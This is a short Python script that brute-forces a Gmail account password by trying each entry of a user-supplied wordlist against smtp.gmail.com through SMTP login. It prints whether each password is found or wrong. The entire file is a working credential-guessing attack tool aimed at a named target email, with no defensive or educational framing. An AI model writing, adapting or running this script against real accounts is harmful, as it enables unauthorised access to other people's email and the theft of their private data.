import smtplib
from termcolor import colored

# Connect to Gmail's SMTP server
server = smtplib.SMTP('smtp.gmail.com', 587)
server.ehlo()
server.starttls()

# Input target email and path to password file
user = input('[*] Enter Target Email: ')
passwfile = input('[*] Enter path to password file: ')
file = open(passwfile, 'r')

# Loop through passwords in file
for password in file:
    password = password.strip()  # Remove any extra whitespace or newline characters
    try:
        # Attempt login
        server.login(user, password)
        print(colored(f"[*] Password Found: {password}", 'green'))
        file.close()
        server.quit()
        exit(0)  # Exit the script after successful login
    except smtplib.SMTPAuthenticationError:
        print(colored(f"[*] Wrong Pass: {password}", 'red'))
    except Exception as e:
        print(colored(f"[*] An error occurred: {str(e)}", 'yellow'))
        continue

print(colored("[*] Password not found in the provided file.", 'red'))
file.close()
server.quit()
